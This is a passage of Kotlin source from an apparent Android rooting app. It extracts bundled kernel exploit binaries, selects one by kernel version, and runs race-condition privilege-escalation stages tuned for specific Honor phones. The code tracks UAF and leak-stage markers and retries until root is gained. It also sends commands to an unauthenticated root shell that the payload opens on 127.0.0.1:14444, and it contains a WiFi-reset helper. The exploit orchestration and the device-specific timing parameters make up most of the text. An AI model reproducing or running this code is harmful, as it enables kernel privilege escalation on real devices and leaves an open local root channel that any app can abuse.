     * 重置网络栈：软重启（ksud soft-reboot / zygote restart）只重建 framework，不重启
     * wpa_supplicant / WiFi HAL / Telephony 数据链路，导致 WifiService、ConnectivityService
     * 与底层状态机不同步。表现：WiFi 开关点了没反应/弹回，或移动数据开关开着却连不上。
     *
     * 【为什么旧版无效】旧脚本把所有 svc 输出重定向到 /dev/null，只靠末尾 echo 判断成功；
     * 14444 socket 通道里 svc 就算失败也会被吞掉，日志只看到 NETWORK_RESET_DONE，
     * 实际 WiFi 根本没打开。
     *
     * 【2026-12-20 二次修复】即使保留了输出，深度模式校验仍只看 settings global
     * wifi_on==1——但 svc wifi enable 几乎总会立刻把这个值写回 1，不管 wlan0 有没有
     * 真的关联上 AP，于是用户看到的就是「WiFi 开关/图标常亮，却始终连不上网」。
     * 同样，飞行模式强制重建 framework 这一步原本只在 wifi_on!=1 时才触发，而这个
     * 条件几乎不可能成立，等于形同虚设。现在改为：深度模式下无条件切一次飞行模式、
     * 额外发 cmd wifi reconnect，并轮询 wlan0 真实拿到 IP（而非只看开关状态）才算
     * 成功，拿不到 IP 就如实报错，不再误报"已修复"。
     */
    fun resetNetworkStack(
        includeMobileData: Boolean = true,
        deepWifi: Boolean = false
    ): Result<Unit> = runCatching {
        // 【2026-12-20 根因纠错】绝不主动关 WiFi：svc wifi disable / 飞行模式切换
        // 都会令 QCA6490 走 vdev 销毁→psoc idle→hif_pci_disable_bus(PCIe 断电)，
        // 2~3 秒后的 enable 撞进半关不关状态→MHI 上电超时→fallback firmware -110，
        // 芯片卡死在 Firmware Download Error→DISABLE。改为只做温和重连。
        val dataDisable = if (includeMobileData) "svc data disable >/dev/null 2>&1; " else ""
        val dataEnable = if (includeMobileData) "svc data enable >/dev/null 2>&1; " else ""

        // 仅当 supplicant 已死时温和拉起一次（不先 stop，避免制造状态机抖动）
        val wifiGentle = if (deepWifi) {
            "ip link set wlan0 up >/dev/null 2>&1; " +
                    "WIFI_ON=${'$'}(settings get global wifi_on 2>/dev/null); " +
                    "[ \"${'$'}WIFI_ON\" != \"1\" ] && svc wifi enable >/dev/null 2>&1; " +
                    "SUP=${'$'}(getprop init.svc.wpa_supplicant 2>/dev/null); " +
                    "[ \"${'$'}SUP\" = \"stopped\" ] && setprop ctl.start wpa_supplicant >/dev/null 2>&1; " +
                    "cmd wifi reconnect >/dev/null 2>&1; "
        } else ""

        // 轮询真实 IP（最多 20 秒，每 5 秒补一次 reconnect），而不是只看开关状态。
        val waitIp = if (deepWifi) {
            "i=0; " +
                    "while [ ${'$'}i -lt 20 ]; do " +
                    "WIP=${'$'}(ip addr show wlan0 2>/dev/null | grep -o 'inet [0-9.]*' | head -n1); " +
                    "[ -n \"${'$'}WIP\" ] && break; " +
                    "if [ ${'$'}((i % 5)) -eq 0 ] && [ ${'$'}i -gt 0 ]; then cmd wifi reconnect >/dev/null 2>&1; fi; " +
                    "i=${'$'}((i+1)); " +
                    "sleep 1; " +
                    "done; "
        } else ""

        val script = "echo WIFI_BEFORE=${'$'}(settings get global wifi_on 2>/dev/null); " +
                "CUR_IP=${'$'}(ip addr show wlan0 2>/dev/null | grep -o 'inet [0-9.]*' | head -n1); " +
                "if [ -n \"${'$'}CUR_IP\" ]; then echo ALREADY_CONNECTED=1; fi; " +
                dataDisable +
                dataEnable +
                "sleep 1; " +
                wifiGentle +
                waitIp +
                "echo WIFI_AFTER=${'$'}(settings get global wifi_on 2>/dev/null); " +
                "echo WLAN0_IP=${'$'}(ip addr show wlan0 2>/dev/null | grep -o 'inet [0-9.]*' | head -n1); " +
                "cmd wifi status 2>&1 | head -n 5; " +
                "echo NETWORK_RESET_DONE"

        // 不能只走 Shizuku：没 WiFi 时无线调试/Shizuku 可能起不来，修复入口会死锁。
        // 三条本地通道依次尝试。深度模式下必须真的拿到 IP 才算成功；非深度模式
        // （不涉及 supplicant 重建）仍按开关状态校验，避免改变既有调用方行为。
        var lastOut = ""
        fun verified(out: String): Boolean =
            if (deepWifi) hasWlan0Ip(out) else wifiOnFromOutput(out)
        fun tryChannel(name: String, fn: (String, Int) -> ExecResult): ExecResult? {
            val r = runCatching { fn(script, 30_000) }.getOrNull() ?: return null
            val out = (r.stdout + r.stderr).trim()
            lastOut = out
            val ok = out.contains("NETWORK_RESET_DONE") && verified(out)
            logSink?.invoke(
                "WIFI_RESET[$name] verified=$ok wifi_after=${wifiOnFromOutput(out)} " +
                        "ip=${wlan0IpFromOutput(out) ?: "-"}"
            )
            return if (ok) r else null
        }

        if (tryChannel("socket:14444", ::execRootSocket) != null) return@runCatching Unit
        if (tryChannel("local-su", ::execLocalRoot) != null) return@runCatching Unit
        if (tryChannel("shizuku-su", ::execSu) != null) return@runCatching Unit

        // 【2026-12-20】失败时区分「普通未连上」与「芯片固件崩溃」（后者需完整重启）
        val crashed = deepWifi && wifiFirmwareCrashed()
        val ssrDone = if (crashed) tryCnssSsrReset() else false
        if (crashed) Thread.sleep(6_000)
        throw IllegalStateException(
            if (lastOut.isBlank()) {
                "无本地 Root 通道可用：请先在管理器给 HAN Root 授权 Root，或保持临时 Root 未重启"
            } else if (crashed) {
                "WiFi 芯片固件已崩溃（MHI/Firmware Error）${if (ssrDone) "，已尝试子系统复位仍未恢复" else ""}。" +
                        "请完整重启手机（必须断电重启，不是软重启）让 WiFi 芯片彻底复位；" +
                        "若反复出现，建议卸载最近刷入的第三方 KSU 模块。"
            } else if (deepWifi) {
                "WiFi 开关已打开但未获取到 IP，请在系统设置里重新选择网络。诊断输出：\n${lastOut.take(1200)}"
            } else {
                "WiFi 重置后仍为关闭状态，诊断输出：\n${lastOut.take(1200)}"
            }
        )
    }

    private fun wifiOnFromOutput(out: String): Boolean {
        val last = Regex("WIFI_AFTER=(\\d+)").findAll(out).toList()
            .lastOrNull()?.groupValues?.getOrNull(1)
        if (last == "1") return true
        // settings 不可用时，退回 cmd wifi status 的关键字
        return out.lines().any { line ->
            line.contains("wifi is enabled", ignoreCase = true) ||
                    line.contains("wi-fi is enabled", ignoreCase = true)
        }
    }

    private fun wlan0IpFromOutput(out: String): String? =
        Regex("WLAN0_IP=inet ([0-9.]+)").find(out)?.groupValues?.getOrNull(1)

    /** 深度模式的真正成功标准：wlan0 实际拿到了地址，而不是仅仅开关打开。 */
    private fun hasWlan0Ip(out: String): Boolean = !wlan0IpFromOutput(out).isNullOrBlank()

    private fun execDenied(r: ExecResult): Boolean {
        val text = r.stdout + r.stderr
        return r.exitCode == 126 || r.exitCode == 127 ||
            text.contains("inaccessible", ignoreCase = true) ||
            text.contains("not found", ignoreCase = true) ||
            text.contains("denied", ignoreCase = true) ||
            text.contains("not permitted", ignoreCase = true) ||
            text.contains("rejected", ignoreCase = true) ||
            text.contains("not allowed", ignoreCase = true) ||
            text.contains("read-only", ignoreCase = true)
    }

    /** 以 root 执行命令：14444 root socket → 本地 su → Shizuku su（不把 Shell 授权当唯一通道） */
    private fun execRoot(cmd: String, timeoutMs: Int = 30_000): ExecResult {
        val quoted = cmd.replace("'", "'\\''")
        val attempts = listOf(
            { execRootSocket(cmd, timeoutMs) },
            { execLocalRoot(cmd, timeoutMs) },
            { exec("su -c '$quoted'", timeoutMs) }
        )
        var last: ExecResult? = null
        for (run in attempts) {
            val r = runCatching { run() }.getOrNull() ?: continue
            last = r
            if (!execDenied(r)) return r
        }
        return last ?: throw IllegalStateException("无可用 Root 通道")
    }

    /** 直接连接 root_payload 暴露的 127.0.0.1:14444 root shell */
    private fun execRootSocket(cmd: String, timeoutMs: Int): ExecResult {
        val socket = java.net.Socket()
        try {
            socket.connect(java.net.InetSocketAddress("127.0.0.1", 14444), 3_000)
            socket.soTimeout = timeoutMs
            val writer = socket.getOutputStream().bufferedWriter()
            writer.write(cmd)
            writer.write("\n")
            writer.flush()
            socket.shutdownOutput()
            val out = socket.getInputStream().bufferedReader().use { it.readText() }
            val result = ExecResult(0, out, "")
            logExec(cmd, result, "socket:14444")
            return result
        } finally {
            runCatching { socket.close() }
        }
    }

    /** App 直接调用 su（KernelSU 已授权时可用）。
     *  【坑】App 进程 PATH 里通常没有 su，直接 ProcessBuilder("su") 会报
     *  "Cannot run program su: error=2"。这里按绝对路径逐个兜底。 */
    private fun execLocalRoot(cmd: String, timeoutMs: Int): ExecResult {
        val candidates = listOf(
            "/data/adb/ksu/bin/su",
            "/system/bin/su",
            "/system/xbin/su",
            "/sbin/su",
            "/su/bin/su",
            "su"
        )
        var lastError: Throwable? = null
        for (su in candidates) {
            val p = try {
                ProcessBuilder(su, "-c", cmd).redirectErrorStream(true).start()
            } catch (e: Throwable) {
                lastError = e
                continue
            }
            val out = StringBuilder()
            val reader = Thread {
                BufferedReader(InputStreamReader(p.inputStream)).forEachLine { out.appendLine(it) }
            }
            reader.isDaemon = true
            reader.start()
            val finished = p.waitFor(timeoutMs.toLong(), java.util.concurrent.TimeUnit.MILLISECONDS)
            if (!finished) {
                try { p.destroy() } catch (_: Throwable) {}
                throw IllegalStateException("root 命令超时")
            }
            reader.join(1000)
            val result = ExecResult(p.exitValue(), out.toString(), "")
            logExec(cmd, result, "su:local:$su")
            return result
        }
        throw IllegalStateException("未找到 su：${lastError?.message ?: "路径均不可用"}")
    }

    /**
     * 读取设备信息，用于兼容性校验（机型/内核/开机时长/KSU 状态）。
     * 这些属性在 App 沙箱内即可直接读取，不依赖 Shizuku 授权——
     * getprop=Build.MODEL、uname=System.getProperty("os.version")、/proc/uptime、/proc/modules 均普通可读。
     */
    fun deviceInfo(): DeviceInfo {
        val model = try { android.os.Build.MODEL } catch (e: Throwable) { "" }
        val uname = try { System.getProperty("os.version")?.trim() ?: "" } catch (e: Throwable) { "" }
        // ro.build.display.id 在普通 App 沙箱内可读，荣耀 MagicOS 上就是完整系统版本串
        val systemRaw = try {
            android.os.Build.DISPLAY?.trim()?.ifEmpty { android.os.Build.VERSION.RELEASE } ?: android.os.Build.VERSION.RELEASE
        } catch (e: Throwable) { android.os.Build.VERSION.RELEASE }
        // MagicOS 展示：去掉前缀里的机型串（MAG-AN00），只留版本号
        val system = if (model.isNotEmpty() && systemRaw.startsWith(model, ignoreCase = true))
            systemRaw.substring(model.length).trim().ifEmpty { systemRaw }
        else systemRaw
        // /proc/uptime 在部分 App 沙箱下不可读，改用系统 API（含深度睡眠，等价于开机至今）
        val uptime = try { android.os.SystemClock.elapsedRealtime() / 1000L } catch (e: Throwable) { 0L }
        val ksuLoaded = try {
            java.io.File("/proc/modules").readText().contains("kernelsu", ignoreCase = true)
        } catch (e: Throwable) { false }
        return DeviceInfo(model, system, uname, uptime, ksuLoaded)
    }

    enum class KernelMode { TARGET_515194, TARGET_515180, KSU_510, KSU_61, UNSUPPORTED }

    data class DeviceInfo(val model: String, val systemVersion: String, val kernel: String,
                          val uptimeSec: Long, val ksuLoaded: Boolean) {
        /**
         * 5.15.194/5.15.180 走各自内置 payload + ko_patch；5.10.* 走 143204 竞态链（pwn_stage_510 + ko_patch）；6.1.* 走 98260；其他内核拦截。
         * 【放宽哈希】同一安卓大版本的内核是同一份 GKI 构建，末尾 g<hash> 只是不同厂商/分支的构建号，
         * 结构体偏移不变；旧版写死完整哈希导致 5.15.180 其它构建被误判不兼容。改为按主版本前缀匹配。
         */
        val kernelMode: KernelMode
            get() = when {
                kernel.startsWith("5.15.194-") -> KernelMode.TARGET_515194
                kernel.startsWith("5.15.180-") -> KernelMode.TARGET_515180
                kernel.startsWith("5.10.") -> KernelMode.KSU_510
                kernel.startsWith("6.1.") -> KernelMode.KSU_61
                else -> KernelMode.UNSUPPORTED
            }
        /** 兼容行展示用：完整内核版本串（含构建哈希），便于反馈时定位具体构建 */
        val kernelDisplay: String
            get() = kernel.ifEmpty { "-" }
        /** 兼容行只显示数字部分，如 5.15.194 / 5.10.236 / 6.1.157 */
        val kernelShort: String
            get() = Regex("^\\d+\\.\\d+\\.\\d+").find(kernel)?.value ?: kernel.ifEmpty { "-" }
        val supportedKernel: Boolean
            get() = kernelMode != KernelMode.UNSUPPORTED
        val pwnAsset: String
            get() = when (kernelMode) {
                KernelMode.TARGET_515180 -> "pwn_stage_180"
                KernelMode.KSU_510 ->
                    // 两个 5.10 GKI 构建的 143204 参数不同（fair_sched_class / security_hook_heads），
                    // 按完整构建串分流，避免用错 slide 基准导致提权失败。
                    if (kernel.contains("g3f22bda13048")) "pwn_stage_510_g3f22bd" else "pwn_stage_510"
                else -> "pwn_stage"
            }
        /**
         * vermagic 必须跟设备实际内核 release 完全一致，否则 insmod 报 "vermagic mismatch"。
         * 放宽哈希后不能再用内置常量，改用设备内核串 + 固定的 SMP/modversions 后缀。
         */
        val koVermagic: String
            get() = "$kernel SMP preempt mod_unload modversions aarch64"
    }

    /**
     * 把 assets/bin 里的二进制和 ko 释放到 App 外部专属目录，
     * 再由 Shizuku shell 拷贝到 /data/local/tmp 并 chmod 755。
     * 该目录 App 可写、shell 可读，无需 MANAGE_EXTERNAL_STORAGE。
     */
    fun releaseAssets(context: Context): Result<Unit> = runCatching {
        // app 专属外部目录：app 可写，Shizuku(shell) 可读，无需 MANAGE_EXTERNAL_STORAGE
        val extDir = context.getExternalFilesDir(null)
            ?: throw IllegalStateException("外部存储不可用")
        // 先清掉上一轮残留进程，避免 cp 到正在执行的二进制时报 Text file busy
        // 同时删除陈旧的 KASLR/标记文件：重启后 KASLR 重新随机化，旧 slide 会导致
        // pwn_stage stage2 写错内核地址触发 panic，必须每次从干净状态开始
        exec("pkill -x pwn_stage 2>/dev/null; pkill -x root_payload 2>/dev/null; rm -f $DEV/SLIDE_FLAG $DEV/ROOTED_FLAG $DEV/pwn_auto.log; sleep 0.2")
        val list = context.assets.list("bin") ?: emptyArray()
        for (name in list) {
            val publicFile = java.io.File(extDir, name)
            context.assets.open("bin/$name").use { input ->
                publicFile.outputStream().use { out -> input.copyTo(out) }
            }
            // 路径去空格处理：sh -c 里用引号包裹
            val src = publicFile.absolutePath
            val res = exec("rm -f $DEV/$name; cp '$src' $DEV/$name && chmod 755 $DEV/$name", timeoutMs = 30_000)
            if (res.exitCode != 0) throw IllegalStateException("release $name failed: ${res.stderr}")
        }
        // 两套 payload 都随包发布，按当前内核把其中一份落为 /data/local/tmp/pwn_stage，
        // 保持进程名不变，便于 pkill/pgrep 与既有日志链路继续工作。
        val selected = deviceInfo().pwnAsset
        val selectedSrc = java.io.File(extDir, selected).absolutePath
        val selectRes = exec("cp '$selectedSrc' $PWN && chmod 755 $PWN", timeoutMs = 30_000)
        if (selectRes.exitCode != 0) throw IllegalStateException("select $selected failed: ${selectRes.stderr}")
    }

    /**
     * 严格还原 uarbuild/auto_run.sh 的"开机满 3 分钟 + 连续 3 次稳定"机制：
     *   sys.boot_completed == 1 && uptime >= 180 && idle >= 550
     * 三个条件同时满足才记 1 次稳定；任意一次不满足立刻清零重来；
     * 连续 stableRounds(3) 次满足才返回；每轮固定 sleep 8s；最多 maxRounds(90) 轮。
     * idle 取自真实命令 `top -b -n 1 -m 1 2>/dev/null | sed -n '4p'` 中的 `NNN%idle`，
     * 而不是 /proc/loadavg 近似值（原脚本实测 18:26 出现 idle 9->579 波动，单次高会误判）。
     */
    fun waitForIdle(
        minUptimeSec: Long = 180,
        minIdle: Int = 550,
        stableRounds: Int = 3,
        maxRounds: Int = 90,
        onProgress: (String) -> Unit
    ) {
        // 兼容 "93%idle" / "93% idle" / "93.0%idle" 等 toybox top 输出格式
        val idleRe = Regex("""(\d+(?:\.\d+)?)%?\s*idle""", RegexOption.IGNORE_CASE)
        var stable = 0
        var firstEligibleRound = 0
        for (round in 1..maxRounds) {
            val boot = execSafe("getprop sys.boot_completed").trim()
            val uptime = execSafe("cat /proc/uptime").trim().split(" ")
                .firstOrNull()?.toDoubleOrNull()?.toLong() ?: 0L
            val topLine = execSafe("top -b -n 1 -m 1 2>/dev/null | sed -n '4p'")
            val idle = idleRe.find(topLine)?.groupValues?.get(1)?.toDoubleOrNull()?.toInt() ?: 0

            if (boot == "1" && uptime >= minUptimeSec && firstEligibleRound == 0) {
                firstEligibleRound = round
            }
            // 开机已满足但 idle 长时间不达标：直接终止，避免一直空等
            if (firstEligibleRound > 0 && round - firstEligibleRound >= 20 && stable < stableRounds) {
                throw IllegalStateException(
                    "CPU 负载持续偏高（idle<$minIdle%），请关闭高占用应用后稍后再试"
                )
            }

            val ok = boot == "1" && uptime >= minUptimeSec && idle >= minIdle
            stable = if (ok) stable + 1 else 0

            onProgress("等待稳定 [$round/$maxRounds] boot=$boot uptime=${uptime}s " +
                       "idle=${idle}% 门槛=$minIdle% stable=$stable/$stableRounds")

            if (stable >= stableRounds) return
            Thread.sleep(8000)
        }
        throw IllegalStateException(
            "等待稳定超时：${maxRounds} 轮内未达成 " +
            "boot=1 && uptime>=${minUptimeSec}s && idle>=${minIdle}% 连续 ${stableRounds} 次"
        )
    }

    /** 竞态模式：快速模式只轮转已验证成功组合的全部时序；全量模式扫描所有组合。 */
    enum class RaceMode { FAST, FULL_SCAN }

    /** 执行提权：后台 setsid 启动 pwn_stage，轮询结果。
     *  FAST：按机型把已验证成功组合排前（荣耀100/200/90GT 各自优先），每组跑满 8 组 lead/qlag；
     *        未命中再退回全量扫描，避免成功组合因时序错过后长期漂在后面组合。
     *  FULL_SCAN：原有自动扫描模式，遍历所有 CPU 组合 + 时序。 */
    fun runExploit(onProgress: (String) -> Unit, mode: RaceMode = RaceMode.FULL_SCAN): Result<Unit> = runCatching {
        fun killPwn() {
            exec("pkill -x pwn_stage 2>/dev/null; pkill -x root_payload 2>/dev/null")
        }
        fun startStage(env: String) {
            // 【坑】环境变量必须经 env 传给 setsid 启动的程序。直接写 `setsid REBIRTH_SCAN=1 ./pwn_stage`
            // 会让 setsid 把 "REBIRTH_SCAN=1" 当作可执行文件名，报 No such file 后什么都没跑。
            exec("cd $DEV && rm -f pwn_auto.log && (setsid ${env}./pwn_stage > pwn_auto.log 2>&1 < /dev/null &)", timeoutMs = 15_000)
            Thread.sleep(1500)
            val alive = execSafe("pgrep -x pwn_stage | head -1").trim()
            if (alive.isEmpty()) {
                val bootLog = execSafe("cat $DEV/pwn_auto.log 2>/dev/null").trim()
                killPwn()
                throw IllegalStateException(
                    "pwn_stage 启动失败" + if (bootLog.isNotEmpty()) "\n$bootLog" else ""
                )
            }
        }
        fun dumpDiagnostics(terminal: String) {
            if (!terminal.contains("STEP_ALL_FAILED") &&
                !terminal.contains("QUARANTINE") &&
                !terminal.contains("STAGEA_INVALID")) return
            val combos = execSafe("grep -a 'STEP SCAN combo=' $DEV/pwn_auto.log | tail -n 6").trim()
            val gates = execSafe("grep -aE 'RACEGATE|RACEPOST' $DEV/pwn_auto.log | tail -n 8").trim()
            val stageA = execSafe(
                "grep -aE 'STAGEA|STEPSCAN|STEPCRED|STEPRING|STEPTIMING|STAGEA_INVALID' $DEV/pwn_auto.log | tail -n 12"
            ).trim()
            val stages = execSafe(
                "grep -aE 'STEPBINFO|STEPBAUX|STEPB2_GONE|STEPFCLONE|STEPSPRAY|STEPCAPS|STEPBTRIGGER|STEP attempt' $DEV/pwn_auto.log | tail -n 6"
            ).trim()
            // 关键门限统计：pi=1 / conn=1 各出现多少次，并抓一条 pi=1 的参数行。
            val piStat = execSafe(
                "echo total=\$(grep -ac 'RACEGATE ' $DEV/pwn_auto.log); " +
                "echo pi1=\$(grep -a 'RACEGATE ' $DEV/pwn_auto.log | grep -ac 'pi=1'); " +
                "echo conn1=\$(grep -a 'RACEGATE ' $DEV/pwn_auto.log | grep -ac 'conn=1'); " +
                "echo ooo1=\$(grep -a 'RACEGATE ' $DEV/pwn_auto.log | grep -ac 'ooo=1'); " +
                "grep -a 'RACEGATE ' $DEV/pwn_auto.log | grep -a 'pi=1' | head -1"
            ).trim()
            if (combos.isNotEmpty()) onProgress("扫描组合尾部:\n$combos")
            if (stageA.isNotEmpty()) onProgress("Stage A 采样:\n$stageA")
            if (gates.isNotEmpty()) onProgress("门限采样:\n$gates")
            if (piStat.isNotEmpty()) onProgress("门限统计:\n$piStat")
            if (stages.isNotEmpty()) onProgress("阶段采样:\n$stages")
        }
        // 返回 true=成功；false=本阶段未命中（仅快速模式继续下一阶段）；异常=启动失败/卡死/全量失败。
        fun runStage(
            env: String, label: String, timeoutMs: Long, stallLimitMs: Long, fatalOnMiss: Boolean
        ): Boolean {
            onProgress(label)
            killPwn()
            startStage(env)
            val deadline = System.currentTimeMillis() + timeoutMs
            // 【坑 2026-12-20】旧版用"日志文件字节数是否增长"判断是否有进展。但 payload
            // 卡死时会在同一 attempt 上反复刷 STEP 行，文件大小持续增长，size 判据永远
            // 认为"还活着"→ 无限空转到系统 watchdog / 温度保护重启（X50 实测卡在 attempt
            // 53/88 反复刷 6 分半后整机重启）。改为看"最新进度行内容是否变化"：attempt 号
            // 或时序参数不变即判定卡死，配合全量扫描的硬时长上限，双保险。
            var lastProgress = ""
            var lastChange = System.currentTimeMillis()
            // 【2026-12-20】attempt 号回绕检测：全量扫描表里 attempt 从大变小（如 103→1）
            // 说明扫描表跑完一轮。旧版把它当"进度变化"重置计时，继续空转第二轮第三轮；
            // 实测第一轮 attempt 101/102/103 每个卡 25 秒刷 8 次，回绕后又卡 1/2/3，
            // 4 分钟全耗在这上面。这里记录上一次 attempt 号，回绕时给出提示但不重启
            // （第二轮仍可能命中），主要用于日志可读性与停滞判断的重置。
            var lastAttempt = -1
            fun attemptOf(line: String): Int {
                val m = Regex("attempt=(\\d+)").find(line) ?: return -1
                return m.groupValues[1].toIntOrNull() ?: -1
            }
            // 【2026-12-20】竞态命中后 Stage A 二次采样偶发读到 0x42 poison 会触发
            // QUARANTINE "stage A leak invalid"。这说明竞态参数正确、只是采样时序偶发
            // 不对，有限次自动重启重试比直接判失败更有效（MAA 18:34 日志实证：
            // RACEPOST root=1 + STEP_ROOT stage=1 已命中，却因二次采样终止）。
            var quarantineRetries = 0
            while (System.currentTimeMillis() < deadline) {
                val terminal = execSafe(
                    "grep -aE 'PWN_SUCCESS|PWN_FAILED|STEP_ALL_FAILED|QUARANTINE|STAGEA_INVALID' $DEV/pwn_auto.log | tail -1"
                ).trim()
                if (terminal.contains("PWN_SUCCESS")) {
                    onProgress("提权成功 PWN_SUCCESS")
                    return true
                }
                if (terminal.isNotEmpty()) {
                    // 【2026-12-20】竞态已命中（STEP_ROOT / root=1）但 Stage A 二次采样
                    // 偶发 poison 导致的 QUARANTINE，属可恢复的时序抖动，自动重启最多重试 2 次。
                    // 二次采样成功样本（MAA 18:24 delay=160 lead=5000）证明这条链能通。
                    val hitRaceButSampleFailed = terminal.contains("QUARANTINE") &&
                        terminal.contains("stage A leak invalid") &&
                        execSafe("grep -aE 'STEP_ROOT|root=1' $DEV/pwn_auto.log | head -1").trim().isNotEmpty()
                    if (hitRaceButSampleFailed && quarantineRetries < 2) {
                        quarantineRetries++
                        onProgress("竞态已命中但二次采样偶发失效，自动重启重试 $quarantineRetries/2…")
                        killPwn()
                        Thread.sleep(500)
                        startStage(env)
                        lastProgress = ""
                        lastChange = System.currentTimeMillis()
                        continue
                    }
                    killPwn()
                    onProgress("本轮终止：$terminal")
                    dumpDiagnostics(terminal)
                    if (fatalOnMiss) throw IllegalStateException(terminal)
                    return false
                }
                val latest = execSafe(
                    "grep -aE 'STEP SCAN|STEP attempt|STEP_ROOT|STAGEA' $DEV/pwn_auto.log | tail -1"
                ).trim()
                if (latest != lastProgress) {
                    val a = attemptOf(latest)
                    if (a > 0 && lastAttempt > 0 && a < lastAttempt) {
                        // attempt 号回绕（如 103→1）：扫描表跑完一轮仍未命中
                        onProgress("全量扫描已跑完一轮（attempt $lastAttempt→$a）未命中，继续下一轮…")
                    }
                    if (a > 0) lastAttempt = a
                    lastProgress = latest
                    lastChange = System.currentTimeMillis()
                }
                if (lastProgress.isNotEmpty() && System.currentTimeMillis() - lastChange > stallLimitMs) {
                    killPwn()
                    val tail = execSafe("tail -n 20 $DEV/pwn_auto.log 2>/dev/null").trim()
                    onProgress("进度停滞诊断:\n$tail")
                    throw IllegalStateException(
                        "提权进度停滞超过 ${stallLimitMs / 1000} 秒（停在 $lastProgress），已终止，避免卡死导致重启" +
                        if (tail.isNotEmpty()) "\n--- pwn_auto.log 尾部 ---\n$tail" else ""
                    )
                }
                onProgress(latest.ifEmpty { "提权进行中…" })
                Thread.sleep(3000)
            }
            killPwn()
            if (fatalOnMiss) throw IllegalStateException("提权超时（${timeoutMs / 60_000} 分钟），建议重启后重试")
            return false
        }

        if (mode == RaceMode.FAST) {
            fun profile(cpus: String, delays: String, note: String): Pair<String, String> =
                "env REBIRTH_CPUS=$cpus REBIRTH_DELAYS=$delays REBIRTH_TIMING=1 REBIRTH_PASSES=8 " to note

            // 荣耀200（ELI-AN00）：{3,4,6,5} 是主要命中组合（52/64 都成功过）；
            // {0,5,6,4} 常过门限/post 但 root=0。延迟用奇数个邻域（3/5 个）：
            // pwn_stage 的 timing 索引 = total_attempt % 8，奇数个 delay 时 8 个 pass
            // 能让每个 delay 都轮遍全部 8 组 lead/qlag 时序，覆盖抖动。
            // 【2026-12-20 实机成功】crow 平台（MAA/ELI，均 5.15.194-gd1cdcc28f0f7）
            // 18:24 MAA 全量扫描里 PWN_SUCCESS 的参数是 old=0 morph=7 v=5 q=4 +
            // delay=160 + lead=5000/qlag=0（timing_table[4]）。该组合原本不在任何 FAST
            // profile 里，导致每次都要空跑到全量（耗时 4 分钟）。现在提到首位直击成功点。
            // delay 用 144/160/176：timing=total_attempt%8，pass=1 时 delay=160 恰好取到
            // timing[4]={5000,0}，即成功参数；邻域 144/176 覆盖调度抖动。
            val crowWin = profile("0,7,5,4", "144,160,176", "crow {0,7,5,4} delay=144/160/176 (MAA 160+5000 成功点)")
            val p200 = listOf(
                crowWin,
                profile("3,4,6,5", "52,56,60,64,68", "荣耀200 {3,4,6,5} delay=52/56/60/64/68"),
                profile("0,5,6,4", "76,80,84,108,112", "荣耀200 {0,5,6,4} delay=76/80/84/108/112"),
                profile("2,3,6,4", "84,88,92", "荣耀200 {2,3,6,4} delay=84/88/92")
            )
            // 荣耀100（MAA-AN00）：已验证成功组合，之前快扫没有覆盖，导致空跑到全量。
            val p100 = listOf(
                crowWin,
                profile("1,5,4,6", "80,84,88", "荣耀100 {1,5,4,6} delay=80/84/88")
            )
            // 90GT/PGT-AN10（kalama，8 Gen2）：{2,3,6,4} delay=84 是本机实测成功点
            // （12:57 全量扫描 attempt=51 stage=2 → PWN_SUCCESS，仅 15 秒命中）。
            // 【2026-12-20 关键修复】delay 必须是奇数个！pwn_stage 里
            //   total_attempt = pwn_pass * delay_count + attempt_index;
            //   ti = total_attempt % 8; lead/qlag = timing_table[ti]
            // delay_count=2（偶数）时，delay=84（index 0）只能配到 ti=0/2/4/6，
            // delay=88（index 1）只能配到 ti=1/3/5/7。而 12:57 成功点的真实参数是
            // delay=84 + lead=2000/qlag=0（ti=3）——偶数 delay 配奇数 ti，
            // 在当前 FAST 里根本不会被跑到，所以每次都空跑到全量才命中。
            // 改成 3 个 delay（奇数）后，每个 delay 都能轮遍全部 8 组 lead/qlag，
            // 成功点 delay=84 + ti=3 在 pass=1 即被覆盖。
            val p90 = listOf(
                profile("2,3,6,4", "84,88,92", "90GT {2,3,6,4} delay=84/88/92 (本机 12:57 成功点 84+lead2000)")
            )
            // 5.10（ALI-AN00/parrot，骁龙 6 Gen 1 = 4×A78@2.2G + 4×A55@1.8G，
            // cpu0-3 小核 / cpu4-7 大核，无超大核）：143204 竞态从未命中过，
            // 但 16:37 全量日志里 combo 23 {2,3,4,7} + delay=52 + qlag=2000 曾到
            // pooo=1（UAF 写生效，仅 last-mile rmem 未清零）。
            // 竞态要求 v/q 同 cluster 低延迟同步 → v/q 放 A78 大核(4-7)，
            // old/morph 放 A55 小核制造窗口。最接近命中的组合排首位，再补一组
            // v/q 相邻大核（6,5）样本，最后跟 5.15 已验证的通用组合。
            // 【2026-12-20 关键进展】16:37 日志里唯一一次 pooo=1（UAF 写生效，
            // rmem=1344/bl=0，门限 pi=1 conn=1 ooo=1 lbv=1 全过）的参数是
            // old=0 morph=7 v=5 q=4 + delay=144 + lead=2000/qlag=0。但该组合既不在
            // 原 FAST profile、也不在全量扫描表里，等于每次都绕开了唯一命中点。
            // 现把它提到首位，delay 聚焦 136/144/160 高延迟邻域（timing 8 组轮转
            // 含 {2000,0}，一定能覆盖 lead=2000/qlag=0），优先复现这个半命中。
            val p510 = listOf(
                profile("0,7,5,4", "136,144,160", "5.10 {0,7,5,4} delay=136/144/160 (16:37 pooo=1 命中点)"),
                profile("2,3,4,7", "48,52,56,60,64", "5.10 {2,3,4,7} delay=48/52/56/60/64"),
                profile("2,3,6,5", "48,52,56,60,64", "5.10 {2,3,6,5} delay=48/52/56/60/64"),
                profile("0,5,6,4", "52,56,60,64,68", "5.10 {0,5,6,4} delay=52/56/60/64/68"),
                profile("3,4,6,5", "52,56,60,64,68", "5.10 {3,4,6,5} delay=52/56/60/64/68")
            )
            val info = deviceInfo()
            val board = try { android.os.Build.BOARD } catch (_: Throwable) { "" }
            // 【2026-12-20 按用户要求改为「严格只跑本机」】
            // 旧版每个机型都把其它机型的列表拼在后面兜底（如 kalama = p90+p200+p100），
            // 导致 MAG-AN00 跑 7 组、其中 crow(MAA/ELI 专用)重复两次，既慢又无效。
            // 现在每台设备只跑自己已验证成功的组合；不命中就快速进全量扫描兜底。
            val known = when {
                info.model == "ALI-AN00" || board == "parrot" -> p510
                info.model == "MAA-AN00" -> p100
                info.model == "ELI-AN00" -> p200
                info.model in setOf("MAG-AN00", "PGT-AN10") || board == "kalama" -> p90
                // 未知机型没有专属已验证组合，用最通用的 90GT/200 各一组快速试，
                // 仍不命中就进全量，避免拼一长串别人的列表。
                else -> listOf(
